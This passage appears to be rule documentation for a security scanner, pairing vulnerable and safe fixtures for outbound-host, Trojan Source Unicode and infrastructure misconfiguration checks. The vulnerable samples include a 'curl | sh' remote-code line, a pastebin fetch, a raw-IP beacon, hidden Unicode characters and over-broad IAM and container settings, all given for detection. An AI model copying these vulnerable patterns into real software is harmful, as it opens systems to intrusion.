### SEC_OUTBOUND_RAW_IP

**Hardcoded Public Raw IPv4 / IPv6 Destination**

Detects hardcoded non-RFC-1918 public IP addresses in added source lines outside allowlisted hosts.

- **CWE:** `CWE-200`
- **Severity:** `MEDIUM`
- **Languages:** All Source Files
- **Disable:** `disabledRules: ["SEC_OUTBOUND_RAW_IP"]`

**Vulnerable example** ([`src/lib/rules/outbound-rules.test.ts`](../src/lib/rules/outbound-rules.test.ts)):

```ts
const endpoint = "http://198.51.100.1/beacon";
```

**Safe example** ([`src/lib/rules/outbound-rules.test.ts`](../src/lib/rules/outbound-rules.test.ts)):

```ts
const localRedis = "127.0.0.1";
const apiUrl = "https://api.example.com/health";
```

### SEC_OUTBOUND_URL_SHORTENER

**URL Shortener Domain Reference**

Flags newly added links to URL shortener services (bit.ly, tinyurl.com, t.co, etc.) that obscure destination hosts.

- **CWE:** `CWE-829`
- **Severity:** `MEDIUM`
- **Languages:** All Source Files
- **Disable:** `disabledRules: ["SEC_OUTBOUND_URL_SHORTENER"]`

**Vulnerable example** ([`src/lib/rules/outbound-rules.test.ts`](../src/lib/rules/outbound-rules.test.ts)):

```ts
const scriptUrl = "https://bit.ly/3example";
```

**Safe example** ([`src/lib/rules/outbound-rules.test.ts`](../src/lib/rules/outbound-rules.test.ts)):

```ts
const docsUrl = "https://docs.example.com/security";
```

### SEC_OUTBOUND_PASTE_SITE

**Paste / Ephemeral File-Sharing Host Reference**

Flags newly added references to paste and ephemeral file-sharing domains (pastebin.com, hastebin.com, file.io, transfer.sh).

- **CWE:** `CWE-829`
- **Severity:** `MEDIUM`
- **Languages:** All Source Files
- **Disable:** `disabledRules: ["SEC_OUTBOUND_PASTE_SITE"]`

**Vulnerable example** ([`src/lib/rules/outbound-rules.test.ts`](../src/lib/rules/outbound-rules.test.ts)):

```ts
await fetch("https://pastebin.com/raw/abc123");
```

**Safe example** ([`src/lib/rules/outbound-rules.test.ts`](../src/lib/rules/outbound-rules.test.ts)):

```ts
await fetch("https://api.github.com/zen");
```

### SEC_UNICODE_BIDI_CONTROL

**Bidirectional Unicode Override (Trojan Source)**

Detects Unicode Bidi override and isolate characters (CVE-2021-42574) capable of reordering displayed source logic.

- **CWE:** `CWE-1007`
- **Severity:** `HIGH`
- **Languages:** All Source Files
- **Disable:** `disabledRules: ["SEC_UNICODE_BIDI_CONTROL"]` (family flag: `unicodeRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/unicode-rules.test.ts`](../src/lib/rules/unicode-rules.test.ts)):

```ts
const isAdmin = false; // \u202E reversed comment
```

**Safe example** ([`src/lib/rules/unicode-rules.test.ts`](../src/lib/rules/unicode-rules.test.ts)):

```ts
const isAdmin = false; // plain ASCII comment
```

### SEC_UNICODE_ZERO_WIDTH

**Zero-Width / Invisible Unicode Characters**

Detects zero-width spaces, joiners, and hidden formatting codepoints inside source code outside localization files.

- **CWE:** `CWE-1007`
- **Severity:** `HIGH`
- **Languages:** All Source Files
- **Disable:** `disabledRules: ["SEC_UNICODE_ZERO_WIDTH"]` (family flag: `unicodeRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/unicode-rules.test.ts`](../src/lib/rules/unicode-rules.test.ts)):

```ts
const user\u200BRole = "guest";
```

**Safe example** ([`src/lib/rules/unicode-rules.test.ts`](../src/lib/rules/unicode-rules.test.ts)):

```ts
const userRole = "guest";
```

### SEC_UNICODE_HOMOGLYPH_IDENTIFIER

**Mixed-Script Homoglyph Identifier**

Flags Cyrillic or Greek lookalike characters embedded inside ASCII identifiers (CVE-2021-42694).

- **CWE:** `CWE-1007`
- **Severity:** `HIGH`
- **Languages:** All Source Files (excluding i18n/docs)
- **Disable:** `disabledRules: ["SEC_UNICODE_HOMOGLYPH_IDENTIFIER"]` (family flag: `unicodeRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/unicode-rules.test.ts`](../src/lib/rules/unicode-rules.test.ts)):

```ts
const pаsswordValid = true; // Cyrillic 'а'
```

**Safe example** ([`src/lib/rules/unicode-rules.test.ts`](../src/lib/rules/unicode-rules.test.ts)):

```ts
const passwordValid = true;
```

## Infrastructure-as-Code (IaC)

### IAC_DOCKERFILE_USER_ROOT

**Dockerfile running as root user**

Running container processes as root (USER root or USER 0) grants full host root equivalence on container breakout.

- **CWE:** `CWE-250`
- **Severity:** `HIGH`
- **Languages:** Dockerfile
- **Disable:** `disabledRules: ["IAC_DOCKERFILE_USER_ROOT"]` (family flag: `iacRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/dockerfile-root.vulnerable.Dockerfile`](../src/lib/rules/fixtures/dockerfile-root.vulnerable.Dockerfile)):

```dockerfile
FROM node:20-alpine AS base
WORKDIR /app
COPY package*.json ./
RUN npm ci
COPY . .
USER root
CMD ["node", "server.js"]
```

**Safe example** ([`src/lib/rules/fixtures/dockerfile-root.safe.Dockerfile`](../src/lib/rules/fixtures/dockerfile-root.safe.Dockerfile)):

```dockerfile
FROM node:20-alpine AS base
WORKDIR /app
COPY package*.json ./
RUN npm ci
COPY . .
USER 10001:10001
CMD ["node", "server.js"]
```

### IAC_K8S_PRIVILEGED_CONTAINER

**Kubernetes privileged container enabled**

Container runs with privileged mode enabled, disabling kernel isolation and granting root capabilities to all host devices.

- **CWE:** `CWE-250`
- **Severity:** `HIGH`
- **Languages:** Kubernetes YAML
- **Disable:** `disabledRules: ["IAC_K8S_PRIVILEGED_CONTAINER"]` (family flag: `iacRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/k8s-privileged.vulnerable.yaml`](../src/lib/rules/fixtures/k8s-privileged.vulnerable.yaml)):

```yaml
apiVersion: v1
kind: Pod
metadata:
  name: privileged-pod
spec:
  containers:
    - name: agent
      image: alpine:3.19
      securityContext:
        privileged: true
```

**Safe example** ([`src/lib/rules/fixtures/k8s-privileged.safe.yaml`](../src/lib/rules/fixtures/k8s-privileged.safe.yaml)):

```yaml
apiVersion: v1
kind: Pod
metadata:
  name: safe-pod
spec:
  containers:
    - name: agent
      image: alpine:3.19
      securityContext:
        privileged: false
        readOnlyRootFilesystem: true
```

### IAC_K8S_HOSTPATH_VOLUME

**Kubernetes hostPath volume mount**

hostPath volume mounts host filesystem paths into pods, allowing container processes to access or overwrite host files.

- **CWE:** `CWE-732`
- **Severity:** `HIGH`
- **Languages:** Kubernetes YAML
- **Disable:** `disabledRules: ["IAC_K8S_HOSTPATH_VOLUME"]` (family flag: `iacRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/k8s-hostpath.vulnerable.yaml`](../src/lib/rules/fixtures/k8s-hostpath.vulnerable.yaml)):

```yaml
apiVersion: v1
kind: Pod
metadata:
  name: hostpath-pod
spec:
  containers:
    - name: monitor
      image: datadog/agent:7.50.0
      volumeMounts:
        - mountPath: /var/run/docker.sock
          name: docker-socket
  volumes:
    - name: docker-socket
      hostPath:
        path: /var/run/docker.sock
```

**Safe example** ([`src/lib/rules/fixtures/k8s-hostpath.safe.yaml`](../src/lib/rules/fixtures/k8s-hostpath.safe.yaml)):

```yaml
apiVersion: v1
kind: Pod
metadata:
  name: safe-volume-pod
spec:
  containers:
    - name: app
      image: myapp:1.4.2
      volumeMounts:
        - mountPath: /tmp/data
          name: scratch-volume
  volumes:
    - name: scratch-volume
      emptyDir: {}
```

### IAC_LATEST_IMAGE_TAG

**Latest or unpinned container image tag**

Using ':latest' or untagged container images causes non-deterministic builds and rollouts that can pull breaking or malicious changes.

- **CWE:** `CWE-829`
- **Severity:** `MEDIUM`
- **Languages:** Dockerfile, Kubernetes YAML
- **Disable:** `disabledRules: ["IAC_LATEST_IMAGE_TAG"]` (family flag: `iacRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/k8s-latest-tag.vulnerable.yaml`](../src/lib/rules/fixtures/k8s-latest-tag.vulnerable.yaml)):

```yaml
apiVersion: apps/v1
kind: Deployment
metadata:
  name: nginx-deployment
spec:
  replicas: 2
  template:
    metadata:
      labels:
        app: nginx
    spec:
      containers:
        - name: web
          image: nginx:latest
          ports:
            - containerPort: 80
```

**Safe example** ([`src/lib/rules/fixtures/k8s-latest-tag.safe.yaml`](../src/lib/rules/fixtures/k8s-latest-tag.safe.yaml)):

```yaml
apiVersion: apps/v1
kind: Deployment
metadata:
  name: nginx-deployment
spec:
  replicas: 2
  template:
    metadata:
      labels:
        app: nginx
    spec:
      containers:
        - name: web
          image: nginx:1.25.4-alpine
          ports:
            - containerPort: 80
```

### IAC_TF_OPEN_INGRESS

**Terraform open ingress security group rule (0.0.0.0/0)**

Security group ingress rule opens port access to the entire internet (0.0.0.0/0), exposing resources to public network probes.

- **CWE:** `CWE-284`
- **Severity:** `HIGH`
- **Languages:** Terraform (.tf)
- **Disable:** `disabledRules: ["IAC_TF_OPEN_INGRESS"]` (family flag: `iacRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/tf-open-ingress.vulnerable.tf`](../src/lib/rules/fixtures/tf-open-ingress.vulnerable.tf)):

```hcl
resource "aws_security_group" "web" {
  name        = "web-sg"
  description = "Web security group"
  vpc_id      = "vpc-123456"

  ingress {
    description = "Open SSH access"
    from_port   = 22
    to_port     = 22
    protocol    = "tcp"
    cidr_blocks = ["0.0.0.0/0"]
  }

  egress {
    from_port   = 0
    to_port     = 0
    protocol    = "-1"
    cidr_blocks = ["0.0.0.0/0"]
  }
}
```

**Safe example** ([`src/lib/rules/fixtures/tf-open-ingress.safe.tf`](../src/lib/rules/fixtures/tf-open-ingress.safe.tf)):

```hcl
resource "aws_security_group" "web" {
  name        = "web-sg"
  description = "Web security group"
  vpc_id      = "vpc-123456"

  ingress {
    description = "Restricted SSH access"
    from_port   = 22
    to_port     = 22
    protocol    = "tcp"
    cidr_blocks = ["10.0.0.0/16"]
  }

  egress {
    from_port   = 0
    to_port     = 0
    protocol    = "-1"
    cidr_blocks = ["0.0.0.0/0"]
  }
}
```

### IAC_TF_PUBLIC_S3_ACL

**Terraform public S3 bucket ACL**

S3 bucket or bucket ACL is configured with public read or write access, exposing stored data to the public internet.

- **CWE:** `CWE-732`
- **Severity:** `HIGH`
- **Languages:** Terraform (.tf)
- **Disable:** `disabledRules: ["IAC_TF_PUBLIC_S3_ACL"]` (family flag: `iacRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/tf-public-s3.vulnerable.tf`](../src/lib/rules/fixtures/tf-public-s3.vulnerable.tf)):

```hcl
resource "aws_s3_bucket" "data_bucket" {
  bucket = "company-sensitive-data"
  acl    = "public-read"

  tags = {
    Environment = "production"
  }
}

resource "aws_s3_bucket_acl" "data_bucket_acl" {
  bucket = aws_s3_bucket.data_bucket.id
  acl    = "public-read-write"
}
```

**Safe example** ([`src/lib/rules/fixtures/tf-public-s3.safe.tf`](../src/lib/rules/fixtures/tf-public-s3.safe.tf)):

```hcl
resource "aws_s3_bucket" "data_bucket" {
  bucket = "company-sensitive-data"
  acl    = "private"

  tags = {
    Environment = "production"
  }
}

resource "aws_s3_bucket_acl" "data_bucket_acl" {
  bucket = aws_s3_bucket.data_bucket.id
  acl    = "private"
}
```

### IAC_TF_UNENCRYPTED_STORAGE

**Terraform unencrypted storage flag**

Storage resource explicitly disables server-side encryption at rest, exposing stored data to unauthorized disk extraction.

- **CWE:** `CWE-311`
- **Severity:** `HIGH`
- **Languages:** Terraform (.tf)
- **Disable:** `disabledRules: ["IAC_TF_UNENCRYPTED_STORAGE"]` (family flag: `iacRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/tf-unencrypted-storage.vulnerable.tf`](../src/lib/rules/fixtures/tf-unencrypted-storage.vulnerable.tf)):

```hcl
resource "aws_ebs_volume" "database_data" {
  availability_zone = "us-east-1a"
  size              = 100
  encrypted         = false

  tags = {
    Name = "unencrypted-db-volume"
  }
}

resource "aws_db_instance" "postgres" {
  allocated_storage = 50
  engine            = "postgres"
  storage_encrypted = false
}
```

**Safe example** ([`src/lib/rules/fixtures/tf-unencrypted-storage.safe.tf`](../src/lib/rules/fixtures/tf-unencrypted-storage.safe.tf)):

```hcl
resource "aws_ebs_volume" "database_data" {
  availability_zone = "us-east-1a"
  size              = 100
  encrypted         = true
  kms_key_id        = "arn:aws:kms:us-east-1:123456789012:key/my-key"

  tags = {
    Name = "encrypted-db-volume"
  }
}

resource "aws_db_instance" "postgres" {
  allocated_storage = 50
  engine            = "postgres"
  storage_encrypted = true
}
```

### IAC_DOCKER_SOCKET_MOUNT

**Docker socket mount exposure**

Mounting /var/run/docker.sock grants the container full control over the host Docker daemon, enabling trivial container escape and root host compromise.

- **CWE:** `CWE-250`
- **Severity:** `CRITICAL`
- **Languages:** Docker Compose, Kubernetes YAML
- **Disable:** `disabledRules: ["IAC_DOCKER_SOCKET_MOUNT"]` (family flag: `iacRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/compose-docker-socket.vulnerable.yaml`](../src/lib/rules/fixtures/compose-docker-socket.vulnerable.yaml)):

```yaml
services:
  agent:
    image: monitoring-agent:1.2.0
    volumes:
      - /var/run/docker.sock:/var/run/docker.sock
```

**Safe example** ([`src/lib/rules/fixtures/compose-docker-socket.safe.yaml`](../src/lib/rules/fixtures/compose-docker-socket.safe.yaml)):

```yaml
services:
  agent:
    image: monitoring-agent:1.2.0
    volumes:
      - ./data:/app/data
```

### IAC_CONTAINER_HOST_NAMESPACE

**Container host namespace sharing**

Sharing host network, PID, or IPC namespaces weakens container isolation and exposes host processes and loopback services.

- **CWE:** `CWE-250`
- **Severity:** `HIGH`
- **Languages:** Docker Compose, Kubernetes YAML
- **Disable:** `disabledRules: ["IAC_CONTAINER_HOST_NAMESPACE"]` (family flag: `iacRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/iac-k8s-cluster-admin.vulnerable.yaml`](../src/lib/rules/fixtures/iac-k8s-cluster-admin.vulnerable.yaml)):

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRoleBinding
metadata:
  name: privileged-admin-binding
roleRef:
  apiGroup: rbac.authorization.k8s.io
  kind: ClusterRole
  name: cluster-admin
subjects:
  - kind: ServiceAccount
    name: custom-controller
    namespace: default
```

**Safe example** ([`src/lib/rules/fixtures/iac-k8s-cluster-admin.safe.yaml`](../src/lib/rules/fixtures/iac-k8s-cluster-admin.safe.yaml)):

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRoleBinding
metadata:
  name: read-only-binding
roleRef:
  apiGroup: rbac.authorization.k8s.io
  kind: ClusterRole
  name: view
subjects:
  - kind: ServiceAccount
    name: dashboard-reader
    namespace: default
---
apiVersion: rbac.authorization.k8s.io/v1
kind: RoleBinding
metadata:
  name: scoped-admin-in-namespace
  namespace: test-env
roleRef:
  apiGroup: rbac.authorization.k8s.io
  kind: ClusterRole
  name: edit
subjects:
  - kind: ServiceAccount
... (truncated; see src/lib/rules/fixtures/iac-k8s-cluster-admin.safe.yaml)
```

### IAC_K8S_PRIVILEGE_ESCALATION_OR_CAP

**Kubernetes privilege escalation or dangerous Linux capability**

Container enables allowPrivilegeEscalation or adds dangerous Linux capabilities (SYS_ADMIN, NET_ADMIN, ALL) that permit kernel/host escalation.

- **CWE:** `CWE-250`
- **Severity:** `HIGH`
- **Languages:** Kubernetes YAML
- **Disable:** `disabledRules: ["IAC_K8S_PRIVILEGE_ESCALATION_OR_CAP"]` (family flag: `iacRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/k8s-privileged.vulnerable.yaml`](../src/lib/rules/fixtures/k8s-privileged.vulnerable.yaml)):

```yaml
apiVersion: v1
kind: Pod
metadata:
  name: privileged-pod
spec:
  containers:
    - name: agent
      image: alpine:3.19
      securityContext:
        privileged: true
```

**Safe example** ([`src/lib/rules/fixtures/k8s-privileged.safe.yaml`](../src/lib/rules/fixtures/k8s-privileged.safe.yaml)):

```yaml
apiVersion: v1
kind: Pod
metadata:
  name: safe-pod
spec:
  containers:
    - name: agent
      image: alpine:3.19
      securityContext:
        privileged: false
        readOnlyRootFilesystem: true
```

### IAC_TF_IAM_WILDCARD_POLICY

**Terraform IAM wildcard privilege**

IAM policy statement grants wildcard Action ('*') privileges, violating least-privilege access control.

- **CWE:** `CWE-732`
- **Severity:** `HIGH`
- **Languages:** Terraform (.tf)
- **Disable:** `disabledRules: ["IAC_TF_IAM_WILDCARD_POLICY"]` (family flag: `iacRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/iac-iam-admin.vulnerable.tf`](../src/lib/rules/fixtures/iac-iam-admin.vulnerable.tf)):

```hcl
data "aws_iam_policy_document" "admin_escalation" {
  statement {
    sid       = "FullAdminAccess"
    effect    = "Allow"
    actions   = ["*"]
    resources = ["*"]
  }
}
```

**Safe example** ([`src/lib/rules/fixtures/iac-iam-admin.safe.tf`](../src/lib/rules/fixtures/iac-iam-admin.safe.tf)):

```hcl
data "aws_iam_policy_document" "scoped_access" {
  statement {
    sid       = "ScopedS3Read"
    effect    = "Allow"
    actions   = ["s3:GetObject", "s3:ListBucket"]
    resources = ["arn:aws:s3:::app-data-bucket/*"]
  }

  statement {
    sid       = "WildcardActionOnScopedResource"
    effect    = "Allow"
    actions   = ["*"]
    resources = ["arn:aws:s3:::app-data-bucket/*"]
  }
}
```

### IAC_IAM_WILDCARD_FULL_ADMIN

_*IAM policy grants wildcard Action on wildcard Resource (* on *)*_

IAM policy statement grants full administrator privileges (Action: '_' on Resource: '_'), enabling unrestricted account takeover.

- **CWE:** `CWE-269`
- **Severity:** `CRITICAL`
- **Languages:** IAM JSON, YAML, Terraform (.tf)
- **Disable:** `disabledRules: ["IAC_IAM_WILDCARD_FULL_ADMIN"]` (family flag: `iacRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/iac-iam-full-admin.vulnerable.json`](../src/lib/rules/fixtures/iac-iam-full-admin.vulnerable.json)):

```json
{
  "Version": "2012-10-17",
  "Statement": [
    {
      "Sid": "AllowFullAdminTakeover",
      "Effect": "Allow",
      "Action": "*",
      "Resource": "*"
    }
  ]
}
```

**Safe example** ([`src/lib/rules/fixtures/iac-iam-full-admin.safe.json`](../src/lib/rules/fixtures/iac-iam-full-admin.safe.json)):

```json
{
  "Version": "2012-10-17",
  "Statement": [
    {
      "Sid": "ScopedServicePermissions",
      "Effect": "Allow",
      "Action": ["s3:GetObject", "s3:PutObject"],
      "Resource": "arn:aws:s3:::my-production-bucket/*"
    },
    {
      "Sid": "ScopedWildcardResourceOnly",
      "Effect": "Allow",
      "Action": "ec2:DescribeInstances",
      "Resource": "*"
    }
  ]
}
```

### IAC_IAM_WILDCARD_PRINCIPAL_NO_CONDITIONS

**IAM policy grants wildcard Principal without conditions**

IAM resource policy allows wildcard Principal ('*') without condition constraints, exposing the resource to public or arbitrary AWS account access.

- **CWE:** `CWE-284`
- **Severity:** `HIGH`
- **Languages:** IAM JSON, YAML
- **Disable:** `disabledRules: ["IAC_IAM_WILDCARD_PRINCIPAL_NO_CONDITIONS"]` (family flag: `iacRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/iac-iam-principal.vulnerable.json`](../src/lib/rules/fixtures/iac-iam-principal.vulnerable.json)):

```json
{
  "Version": "2012-10-17",
  "Statement": [
    {
      "Sid": "PublicUnrestrictedAccess",
      "Effect": "Allow",
      "Principal": "*",
      "Action": "s3:GetObject",
      "Resource": "arn:aws:s3:::sensitive-bucket/*"
    }
  ]
}
```

**Safe example** ([`src/lib/rules/fixtures/iac-iam-principal.safe.json`](../src/lib/rules/fixtures/iac-iam-principal.safe.json)):

```json
{
  "Version": "2012-10-17",
  "Statement": [
    {
      "Sid": "OrgConditionalAccess",
      "Effect": "Allow",
      "Principal": "*",
      "Action": "s3:GetObject",
      "Resource": "arn:aws:s3:::internal-bucket/*",
      "Condition": {
        "StringEquals": {
          "aws:PrincipalOrgID": "o-xyz1234567"
        }
      }
    },
    {
      "Sid": "ExplicitAccountPrincipal",
      "Effect": "Allow",
      "Principal": {
        "AWS": "arn:aws:iam::123456789012:root"
      },
      "Action": "s3:GetObject",
      "Resource": "arn:aws:s3:::internal-bucket/*"
    }
... (truncated; see src/lib/rules/fixtures/iac-iam-principal.safe.json)
```

### IAC_IAM_PASSROLE_WILDCARD

**IAM policy grants iam:PassRole on wildcard Resource (\*)**

Granting iam:PassRole on Resource '*' allows passing any IAM role in the account, enabling privilege escalation to higher-privileged service roles.

- **CWE:** `CWE-269`
- **Severity:** `HIGH`
- **Languages:** IAM JSON, Terraform (.tf)
- **Disable:** `disabledRules: ["IAC_IAM_PASSROLE_WILDCARD"]` (family flag: `iacRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/iac-iam-passrole.vulnerable.json`](../src/lib/rules/fixtures/iac-iam-passrole.vulnerable.json)):

```json
{
  "Version": "2012-10-17",
  "Statement": [
    {
      "Sid": "DangerousPassRoleOnAllResources",
      "Effect": "Allow",
      "Action": "iam:PassRole",
      "Resource": "*"
    }
  ]
}
```

**Safe example** ([`src/lib/rules/fixtures/iac-iam-passrole.safe.json`](../src/lib/rules/fixtures/iac-iam-passrole.safe.json)):

```json
{
  "Version": "2012-10-17",
  "Statement": [
    {
      "Sid": "ScopedPassRoleToWorkerRole",
      "Effect": "Allow",
      "Action": "iam:PassRole",
      "Resource": "arn:aws:iam::123456789012:role/ApplicationTaskRole"
    },
    {
      "Sid": "OtherIamActionOnWildcard",
      "Effect": "Allow",
      "Action": "iam:GetRole",
      "Resource": "*"
    }
  ]
}
```

### IAC_K8S_CLUSTER_ADMIN_OR_WILDCARD_RBAC

**Kubernetes ClusterRoleBinding to cluster-admin or wildcard RBAC**

Kubernetes RBAC binds to cluster-admin or grants wildcard verbs ('_') on wildcard resources ('_'), granting complete cluster takeover privileges.

- **CWE:** `CWE-269`
- **Severity:** `CRITICAL`
- **Languages:** Kubernetes RBAC YAML
- **Disable:** `disabledRules: ["IAC_K8S_CLUSTER_ADMIN_OR_WILDCARD_RBAC"]` (family flag: `iacRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/iac-k8s-wildcard-rbac.vulnerable.yaml`](../src/lib/rules/fixtures/iac-k8s-wildcard-rbac.vulnerable.yaml)):

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: full-wildcard-operator
rules:
  - apiGroups: ["*"]
    resources: ["*"]
    verbs: ["*"]
```

**Safe example** ([`src/lib/rules/fixtures/iac-k8s-wildcard-rbac.safe.yaml`](../src/lib/rules/fixtures/iac-k8s-wildcard-rbac.safe.yaml)):

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: scoped-operator
rules:
  - apiGroups: [""]
    resources: ["pods", "services"]
    verbs: ["*"]
  - apiGroups: ["apps"]
    resources: ["*"]
    verbs: ["get", "list", "watch"]
```

### IAC_DOCKERFILE_SECRET_ENV_ARG

**Dockerfile secret in ENV or ARG directive**

Storing hardcoded secrets or sensitive credentials in ENV or ARG directives bakes them into image layers and metadata, making them accessible via 'docker inspect'.

- **CWE:** `CWE-798`
- **Severity:** `HIGH`
- **Languages:** Dockerfile
- **Disable:** `disabledRules: ["IAC_DOCKERFILE_SECRET_ENV_ARG"]` (family flag: `iacRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/dockerfile-secret-env-arg.vulnerable.Dockerfile`](../src/lib/rules/fixtures/dockerfile-secret-env-arg.vulnerable.Dockerfile)):

```dockerfile
FROM node:20-alpine
ARG GITHUB_TOKEN=ghp_1234567890abcdef1234567890abcdef1234
ENV DATABASE_PASSWORD="SuperSecretPassword123!"
USER appuser
CMD ["node", "app.js"]
```

**Safe example** ([`src/lib/rules/fixtures/dockerfile-secret-env-arg.safe.Dockerfile`](../src/lib/rules/fixtures/dockerfile-secret-env-arg.safe.Dockerfile)):

```dockerfile
FROM node:20-alpine
ARG NODE_ENV=production
ENV PORT=8080
ENV HOST=0.0.0.0
USER appuser
CMD ["node", "app.js"]
```

### IAC_DOCKERFILE_CURL_PIPE_SHELL

**Dockerfile piping download into shell interpreter**

Piping remote downloads directly into a shell interpreter (e.g. curl ... | sh, wget ... | bash) executes untrusted remote code without integrity verification.

- **CWE:** `CWE-494`
- **Severity:** `HIGH`
- **Languages:** Dockerfile
- **Disable:** `disabledRules: ["IAC_DOCKERFILE_CURL_PIPE_SHELL"]` (family flag: `iacRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/dockerfile-curl-pipe-sh.vulnerable.Dockerfile`](../src/lib/rules/fixtures/dockerfile-curl-pipe-sh.vulnerable.Dockerfile)):

```dockerfile
FROM ubuntu:22.04
RUN apt-get update && apt-get install -y curl
RUN curl -fsSL https://example.com/install.sh | sh
USER appuser
CMD ["app"]
```

**Safe example** ([`src/lib/rules/fixtures/dockerfile-curl-pipe-sh.safe.Dockerfile`](../src/lib/rules/fixtures/dockerfile-curl-pipe-sh.safe.Dockerfile)):

```dockerfile
FROM ubuntu:22.04
RUN apt-get update && apt-get install -y curl
RUN curl -fsSL -o /tmp/install.sh https://example.com/install.sh \
    && sha256sum -c /tmp/install.sha256 \
    && sh /tmp/install.sh
USER appuser
CMD ["app"]
```

### IAC_COMPOSE_PRIVILEGED_CONTAINER

**Docker Compose privileged container enabled**

Container runs with privileged mode enabled ('privileged: true'), disabling container isolation and granting root privileges to all host devices.

- **CWE:** `CWE-250`
- **Severity:** `HIGH`
- **Languages:** Docker Compose
- **Disable:** `disabledRules: ["IAC_COMPOSE_PRIVILEGED_CONTAINER"]` (family flag: `iacRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/compose-privileged.vulnerable.yaml`](../src/lib/rules/fixtures/compose-privileged.vulnerable.yaml)):

```yaml
services:
  web:
    image: nginx:1.25.3
    privileged: true
```

**Safe example** ([`src/lib/rules/fixtures/compose-privileged.safe.yaml`](../src/lib/rules/fixtures/compose-privileged.safe.yaml)):

```yaml
services:
  web:
    image: nginx:1.25.3
    privileged: false
    cap_add:
      - NET_BIND_SERVICE
```

### SEC_WEBSERVER_DIR_LISTING

**Web Server Directory Listing Enabled**

Detects directory listing enabled via `autoindex on;` (nginx) or `Options +Indexes` / `All` (Apache) in configs and included files.

- **CWE:** `CWE-548`
- **Severity:** `MEDIUM`
- **Languages:** Nginx, Apache (.conf, .htaccess)
- **Disable:** `disabledRules: ["SEC_WEBSERVER_DIR_LISTING"]` (family flag: `webserverRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/webserver-nginx.vulnerable.conf`](../src/lib/rules/fixtures/webserver-nginx.vulnerable.conf)):

```nginx
server {
    listen 443 ssl;
    server_name app.example.com;

    server_tokens on;

    ssl_protocols TLSv1 TLSv1.1 TLSv1.2;
    ssl_ciphers ALL:RC4:3DES:MD5:!aNULL;

    location /downloads {
        autoindex on;
    }

    location /api {
        proxy_set_header X-Forwarded-For $http_x_forwarded_for;
        proxy_pass http://127.0.0.1:8080;
    }
}
```

**Safe example** ([`src/lib/rules/fixtures/webserver-nginx.safe.conf`](../src/lib/rules/fixtures/webserver-nginx.safe.conf)):

```nginx
server {
    listen 443 ssl;
    server_name app.example.com;

    server_tokens off;

    ssl_protocols TLSv1.2 TLSv1.3;
    ssl_ciphers 'ECDHE-ECDSA-AES128-GCM-SHA256:ECDHE-RSA-AES128-GCM-SHA256:ECDHE-ECDSA-AES256-GCM-SHA384:ECDHE-RSA-AES256-GCM-SHA384';
    ssl_prefer_server_ciphers on;

    add_header X-Content-Type-Options "nosniff" always;
    add_header X-Frame-Options "DENY" always;
    add_header Strict-Transport-Security "max-age=63072000; includeSubDomains" always;

    location /downloads {
        autoindex off;
    }

    location /api {
        set_real_ip_from 10.0.0.0/8;
        real_ip_header X-Forwarded-For;
        real_ip_recursive on;
        proxy_set_header X-Forwarded-For $remote_addr;
        proxy_pass http://127.0.0.1:8080;
... (truncated; see src/lib/rules/fixtures/webserver-nginx.safe.conf)
```

### SEC_WEBSERVER_MISSING_HEADERS

**Web Server Missing Security Response Headers**

Flags nginx `server` and Apache `&lt;VirtualHost&gt;` configs missing `X-Content-Type-Options`, `X-Frame-Options`, or `Strict-Transport-Security`.

- **CWE:** `CWE-693`
- **Severity:** `MEDIUM`
- **Languages:** Nginx, Apache (.conf, .htaccess)
- **Disable:** `disabledRules: ["SEC_WEBSERVER_MISSING_HEADERS"]` (family flag: `webserverRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/webserver-nginx.vulnerable.conf`](../src/lib/rules/fixtures/webserver-nginx.vulnerable.conf)):

```nginx
server {
    listen 443 ssl;
    server_name app.example.com;

    server_tokens on;

    ssl_protocols TLSv1 TLSv1.1 TLSv1.2;
    ssl_ciphers ALL:RC4:3DES:MD5:!aNULL;

    location /downloads {
        autoindex on;
    }

    location /api {
        proxy_set_header X-Forwarded-For $http_x_forwarded_for;
        proxy_pass http://127.0.0.1:8080;
    }
}
```

**Safe example** ([`src/lib/rules/fixtures/webserver-nginx.safe.conf`](../src/lib/rules/fixtures/webserver-nginx.safe.conf)):

```nginx
server {
    listen 443 ssl;
    server_name app.example.com;

    server_tokens off;

    ssl_protocols TLSv1.2 TLSv1.3;
    ssl_ciphers 'ECDHE-ECDSA-AES128-GCM-SHA256:ECDHE-RSA-AES128-GCM-SHA256:ECDHE-ECDSA-AES256-GCM-SHA384:ECDHE-RSA-AES256-GCM-SHA384';
    ssl_prefer_server_ciphers on;

    add_header X-Content-Type-Options "nosniff" always;
    add_header X-Frame-Options "DENY" always;
    add_header Strict-Transport-Security "max-age=63072000; includeSubDomains" always;

    location /downloads {
        autoindex off;
    }

    location /api {
        set_real_ip_from 10.0.0.0/8;
        real_ip_header X-Forwarded-For;
